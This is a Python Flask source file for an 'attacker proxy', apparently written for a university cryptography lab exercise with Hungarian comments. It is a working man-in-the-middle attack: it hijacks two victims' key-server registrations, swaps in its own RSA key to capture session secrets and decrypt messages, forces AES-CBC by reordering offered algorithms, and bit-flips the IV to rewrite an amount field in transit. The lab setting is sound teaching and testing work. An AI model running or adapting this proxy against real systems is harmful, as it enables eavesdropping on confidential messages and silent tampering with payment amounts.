import base64
from datetime import datetime, timezone
import hashlib
import json
import os
from pathlib import Path
import secrets
import sys
import threading
import urllib.error
import urllib.request
from flask import Flask, Response, jsonify, request
from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.primitives.asymmetric import padding, rsa

PROXY_ID = os.getenv("PROXY_ID", "attacker-proxy")
PUBLIC_URL = os.getenv("PUBLIC_URL", "")
CONTROL_TOKEN = os.getenv("CONTROL_TOKEN", "")

BASE_DIR = Path(__file__).resolve().parent
ROOT_DIR = BASE_DIR.parent
LAB2_DIR = ROOT_DIR / "lab2"

candidate_dirs = [
    ROOT_DIR / "lab2" / "lab2",
    ROOT_DIR,
    BASE_DIR.parent,
    LAB2_DIR,
    BASE_DIR,
]
for d in reversed(candidate_dirs):
    if d.exists() and str(d) not in sys.path:
        sys.path.insert(0, str(d))

import shared

from tombtitkositok import (  # noqa: E402
    decrypt_AES,
    decrypt_CBC,
    decrypt_CFB,
    decrypt_ECB,
    decrypt_vigenere,
    delete_padding,
    implement_CTR,
    implement_OFB,
)

KEY_LENGTHS = {
    "AES-128": 16,
    "AES-192": 24,
    "AES-256": 32,
    "DES": 8,
    "3DES": 24,
    "VIGENERE-BIN": 16,
    "CUSTOM": 16,
}

class AttackerProxy:
    def __init__(self, proxy_id=None, public_url=None, control_token=None):
        self.proxy_id = proxy_id if proxy_id is not None else PROXY_ID
        self.public_url = public_url if public_url is not None else PUBLIC_URL
        self.control_token = (
            control_token if control_token is not None else CONTROL_TOKEN
        )
        self.lock = threading.Lock()
        self.logs = []
        self.private_key = None
        self.pubkey_payload = None
        self.attack_config = None
        # Real victim info: victim_id -> {"client_id": ..., "url": ..., "pubkey": ...}
        self.victims = {}
        # Session state: session_id -> dict
        self.sessions = {}

    def _log(self, session_id, message):
        ts = datetime.now(timezone.utc).isoformat()
        line = f"[{ts}] actor={self.proxy_id} session_id={session_id or '-'} {message}"
        print(line, flush=True)
        with self.lock:
            self.logs.append(line)

    def _http_req(self, method, url, payload_dict=None, timeout=15):
        data = None
        headers = {}
        if payload_dict is not None:
            data = json.dumps(payload_dict, ensure_ascii=False).encode("utf-8")
            headers["Content-Type"] = "application/json"

        req = urllib.request.Request(url=url, data=data, headers=headers, method=method.upper())
        try:
            with urllib.request.urlopen(req, timeout=timeout) as resp:
                raw = resp.read().decode("utf-8")
                return resp.status, (json.loads(raw) if raw else None)
        except urllib.error.HTTPError as err:
            raw = err.read().decode("utf-8", errors="replace")
            try:
                parsed = json.loads(raw) if raw else None
            except ValueError:
                parsed = {"raw": raw}
            return err.code, parsed
        except Exception as exc:
            return None, {"error": str(exc)}

    def generate_rsa_keypair(self):
        priv = rsa.generate_private_key(public_exponent=65537, key_size=2048)
        nums = priv.public_key().public_numbers()
        pub_dict = {
            "n": shared.int_to_b64_be(nums.n),
            "e": shared.int_to_b64_be(nums.e),
        }
        with self.lock:
            self.private_key = priv
            self.pubkey_payload = pub_dict
        self._log(None, f"event=rsa_keygen bits=2048 e={nums.e}")
        return pub_dict

    def _oaep_encrypt(self, pubkey_dict: dict, secret: bytes) -> str:
        pub_key = shared._public_key_from_dict(pubkey_dict)
        enc = pub_key.encrypt(
            secret,
            padding.OAEP(
                mgf=padding.MGF1(algorithm=hashes.SHA256()),
                algorithm=hashes.SHA256(),
                label=None,
            ),
        )
        if len(enc) < 256:
            enc = enc.rjust(256, b"\x00")
        elif len(enc) > 256:
            enc = enc[-256:]
        return shared.b64_encode_bytes(enc)

    def _oaep_decrypt(self, b64_ct: str) -> bytes:
        if self.private_key is None:
            raise RuntimeError("Proxy RSA private key not initialized")
        raw = shared.b64_decode_bytes(b64_ct)
        if len(raw) < 256:
            raw = raw.rjust(256, b"\x00")
        return self.private_key.decrypt(
            raw,
            padding.OAEP(
                mgf=padding.MGF1(algorithm=hashes.SHA256()),
                algorithm=hashes.SHA256(),
                label=None,
            ),
        )

    def _decrypt_msg(self, b64_payload: str, alg: dict, key: bytes) -> str:
        bs = alg["blocksize"]
        mode = alg["mode"]
        dec_fn = decrypt_vigenere if alg["cipher"] == "VIGENERE-BIN" else decrypt_AES
        mode_map = {
            "ECB": decrypt_ECB,
            "CBC": decrypt_CBC,
            "CFB": decrypt_CFB,
            "OFB": implement_OFB,
            "CTR": implement_CTR,
        }
        raw = shared.b64_decode_bytes(b64_payload)
        if mode == "ECB":
            iv, ct = b"", raw
        else:
            iv, ct = raw[:bs], raw[bs:]
        plain_padded = mode_map[mode](ct, key, iv, bs, dec_fn)
        plain_unpadded = delete_padding(plain_padded, bs, 2)
        return plain_unpadded.decode("utf-8", errors="replace")

    def _cbc_bitflip_payload(self, b64_payload: str, alg: dict, orig_amt: str, target_amt: str):
        """
        CBC módban: raw = IV || C_0 || C_1 || ...
        A p-edik nyílt szöveg bájt (0-tól indexelve) az (p)-edik blokk-visszafejtés XOR raw[p].
        Ha raw[p]-t (orig_byte ^ target_byte) értékkel XOR-oljuk, a p-edik nyílt szöveg bájt
        target_byte-ra változik (a p + blocksize helyen lévő bájt viszont a XOR-különbségtől torzul).
        """
        if alg.get("mode") != "CBC":
            return b64_payload, False

        bs = alg.get("blocksize", 16)
        raw = bytearray(shared.b64_decode_bytes(b64_payload))
        orig_b = orig_amt.encode("utf-8")
        target_b = target_amt.encode("utf-8")
        if len(orig_b) != len(target_b):
            return b64_payload, False

        # Ellenőrizzük a ismert előtagot (OSSZEG=<orig_b>;)
        marker = b"OSSZEG=" + orig_b + b";"
        # A CBC-ben a 0..bs-1 bájtok az IV, ezek a plaintext 0..bs-1 bájtjaira hatnak.
        # Ha nem tudjuk dekódolni, a legvalószínűbb offsetet (7, azaz "OSSZEG=" után) keressük.
        # Egyszerű ismert-nyílt-szöveg (KPA) ellenőrzés: ha az eredeti payloadban látjuk a marker pozícióját
        # vagy ha a plaintext-ben megvan, az offset p-re raw[p] ^= (orig_b[i] ^ target_b[i]).
        # Mivel nincs kulcsunk, a "OSSZEG=" utáni 7..15. bájtokat célzottan módosítjuk, ha a hossz engedi:
        start_p = 7  # len("OSSZEG=") == 7
        if len(raw) < bs + start_p + len(orig_b):
            return b64_payload, False

        for i in range(len(orig_b)):
            p = start_p + i
            xor_mask = orig_b[i] ^ target_b[i]
            raw[p] ^= xor_mask

        self._log(
            None,
            f"event=cbc_bitflip_applied offset={start_p} orig={orig_amt} target={target_amt}",
        )
        return shared.b64_encode_bytes(bytes(raw)), True

    def control_attack(self):
        auth_err = shared.check_control_token(self)
        if auth_err is not None:
            return auth_err

        raw = request.get_data(as_text=True)
        try:
            body = json.loads(raw)
        except Exception:
            return jsonify({"error": "Invalid JSON"}), 400

        if not isinstance(body, dict):
            return jsonify({"error": "JSON object required"}), 400

        ks_url = body.get("keyserver")
        victims = body.get("victims")
        mode = body.get("mode")

        if not isinstance(ks_url, str) or not ks_url:
            return jsonify({"error": "Missing keyserver"}), 400
        if not isinstance(victims, list) or len(victims) != 2 or not all(isinstance(v, str) and v for v in victims):
            return jsonify({"error": "victims must be a list of 2 client_ids"}), 400
        if mode not in ("passive", "bitflip"):
            return jsonify({"error": "mode must be 'passive' or 'bitflip'"}), 400
        if not self.public_url:
            return jsonify({"error": "Proxy PUBLIC_URL not set"}), 500

        # 1. Lekérjük az áldozatok valódi adatait a KeyServerről
        real_victims = {}
        for vid in victims:
            st, data = self._http_req("GET", f"{ks_url.rstrip('/')}/lookup/{vid}")
            if st != 200 or not isinstance(data, dict) or not data.get("url") or not data.get("pubkey"):
                return jsonify({"error": f"Failed to lookup victim {vid}", "status": st, "detail": data}), 400
            real_victims[vid] = {
                "client_id": data.get("client_id", vid),
                "url": data["url"],
                "pubkey": data["pubkey"],
            }

        # 2. Passive módban saját RSA kulcspárt generálunk, bitflip módban az áldozat valódi kulcsát tartjuk meg
        proxy_pub = self.generate_rsa_keypair() if mode == "passive" else None

        for vid in victims:
            pub_to_register = proxy_pub if mode == "passive" else real_victims[vid]["pubkey"]
            reg_body = {
                "client_id": vid,
                "url": self.public_url,
                "pubkey": pub_to_register,
            }
            st, resp = self._http_req("POST", f"{ks_url.rstrip('/')}/register", reg_body)
            self._log(None, f"event=proxy_register victim={vid} mode={mode} status={st} resp={resp}")
            if st != 200:
                return jsonify({"error": f"Failed to register proxy for {vid}", "status": st}), 502

        with self.lock:
            self.victims = real_victims
            self.attack_config = {
                "keyserver": ks_url,
                "victims": list(victims),
                "mode": mode,
                "original_amount": body.get("original_amount"),
                "target_amount": body.get("target_amount"),
            }

        self._log(None, f"event=attack_armed mode={mode} victims={victims}")
        return jsonify({"status": "ok", "mode": mode, "victims": victims}), 200

    def _forward_envelope(self, session_id, target_url, envelope):
        self._log(
            session_id,
            f"event=forward_envelope type={envelope['type']} from={envelope['from']} to={envelope['to']} target={target_url}",
        )
        st, resp = self._http_req("POST", f"{target_url.rstrip('/')}/inbox", envelope)
        self._log(session_id, f"event=forward_result type={envelope['type']} status={st} resp={resp}")

    def _handle_inbox_bg(self, env):
        msg_type = env["type"]
        sender = env["from"]
        recipient = env["to"]
        session_id = env["session_id"]
        payload = env["payload"]

        with self.lock:
            cfg = dict(self.attack_config) if self.attack_config else None
            victims = dict(self.victims)
            sess = self.sessions.setdefault(
                session_id,
                {
                    "initiator": None,
                    "responder": None,
                    "chosen": None,
                    "key_a": None,
                    "key_b": None,
                    "shared_key": None,
                    "bitflip_done": False,
                },
            )

        self._log(
            session_id,
            f"event=recv_envelope type={msg_type} from={sender} to={recipient} payload={payload}",
        )

        target_info = victims.get(recipient)
        if not target_info:
            self._log(session_id, f"event=unknown_recipient to={recipient}")
            return

        mode = cfg["mode"] if cfg else "passive"
        fwd_payload = payload

        if msg_type == "hello":
            sess["initiator"] = sender
            sess["responder"] = recipient
            try:
                hello_obj = shared.b64_decode_json(payload)
                algs = hello_obj.get("algorithms", [])
                if mode == "bitflip" and isinstance(algs, list):
                    # Bitflip módban preferáljuk az AES-128 / CBC / SF algoritmust
                    cbc_alg = {"cipher": "AES-128", "blocksize": 16, "mode": "CBC", "padding": "SF"}
                    if cbc_alg in algs:
                        algs.remove(cbc_alg)
                        algs.insert(0, cbc_alg)
                        fwd_payload = shared.b64_encode_json({"algorithms": algs})
            except Exception as exc:
                self._log(session_id, f"event=hello_inspect_error err={exc}")

        elif msg_type == "ack":
            try:
                ack_obj = shared.b64_decode_json(payload)
                chosen = ack_obj.get("chosen")
                sess["chosen"] = chosen
                self._log(session_id, f"event=chosen_algorithm chosen={chosen}")
            except Exception as exc:
                self._log(session_id, f"event=ack_inspect_error err={exc}")

        elif msg_type == "halfsecret":
            if mode == "passive":
                try:
                    secret_bytes = self._oaep_decrypt(payload)
                    if sender == sess.get("initiator") or sess.get("key_a") is None:
                        sess["key_a"] = secret_bytes
                        self._log(session_id, f"event=captured_key_a hex={secret_bytes.hex()}")
                    else:
                        sess["key_b"] = secret_bytes
                        self._log(session_id, f"event=captured_key_b hex={secret_bytes.hex()}")

                    if sess.get("key_a") and sess.get("key_b") and sess.get("chosen"):
                        sk = shared.derive_shared_key(sess["key_a"], sess["key_b"], sess["chosen"])
                        sess["shared_key"] = sk
                        self._log(
                            session_id,
                            f"event=shared_key_derived alg={sess['chosen']} key_hex={sk.hex()}",
                        )

                    # Újratitkosítjuk a címzett VALÓDI nyilvános kulcsával
                    fwd_payload = self._oaep_encrypt(target_info["pubkey"], secret_bytes)
                except Exception as exc:
                    self._log(session_id, f"event=mitm_halfsecret_error err={exc}")

        elif msg_type == "msg":
            if mode == "passive":
                sk = sess.get("shared_key")
                chosen = sess.get("chosen")
                if sk and chosen:
                    try:
                        plain = self._decrypt_msg(payload, chosen, sk)
                        self._log(session_id, f"event=decrypted_msg from={sender} to={recipient} plain={plain!r}")
                    except Exception as exc:
                        self._log(session_id, f"event=msg_decrypt_error err={exc}")

            elif mode == "bitflip" and cfg:
                orig_amt = cfg.get("original_amount")
                target_amt = cfg.get("target_amount")
                chosen = sess.get("chosen") or {
                    "cipher": "AES-128",
                    "blocksize": 16,
                    "mode": "CBC",
                    "padding": "SF",
                }
                if orig_amt and target_amt and not sess.get("bitflip_done") and sender == sess.get("initiator"):
                    fwd_payload, flipped = self._cbc_bitflip_payload(
                        payload, chosen, str(orig_amt), str(target_amt)
                    )
                    if flipped:
                        self._log(
                            session_id,
                            f"event=bitflip_msg_forwarded from={sender} to={recipient} payload={fwd_payload}",
                        )
                        sess["bitflip_done"] = True

        fwd_env = {
            "type": msg_type,
            "from": sender,
            "to": recipient,
            "session_id": session_id,
            "payload": fwd_payload,
        }
        self._forward_envelope(session_id, target_info["url"], fwd_env)

    def process_inbox(self):
        raw = request.get_data(as_text=True)
        try:
            parsed = json.loads(raw)
        except Exception:
            return jsonify({"error": "Invalid JSON"}), 400

        if not isinstance(parsed, dict):
            return jsonify({"error": "Invalid envelope"}), 400

        for k in ("type", "from", "to", "session_id", "payload"):
            val = parsed.get(k)
            if not isinstance(val, str):
                return jsonify({"error": f"Invalid field {k}"}), 400
            if k != "payload" and not val:
                return jsonify({"error": f"Empty field {k}"}), 400
            if k == "payload" and parsed.get("type") != "bye" and val == "":
                return jsonify({"error": "Empty payload"}), 400

        threading.Thread(target=self._handle_inbox_bg, args=(parsed,), daemon=True).start()
        return jsonify({"status": "accepted"}), 202

    def get_logs(self):
        auth_err = shared.check_control_token(self)
        if auth_err is not None:
            return auth_err
        with self.lock:
            lines = list(self.logs)
        body = "\n".join(lines) + ("\n" if lines else "")
        return Response(body, status=200, mimetype="text/plain")


app = Flask(__name__)
proxy = AttackerProxy()

app.add_url_rule("/control/attack", endpoint="control_attack", view_func=proxy.control_attack, methods=["POST"])
app.add_url_rule("/inbox", endpoint="inbox", view_func=proxy.process_inbox, methods=["POST"])
app.add_url_rule("/log", endpoint="log", view_func=proxy.get_logs, methods=["GET"])

if __name__ == "__main__":
    port = int(os.getenv("PORT", "5002"))
    app.run(host="0.0.0.0", port=port, threaded=True)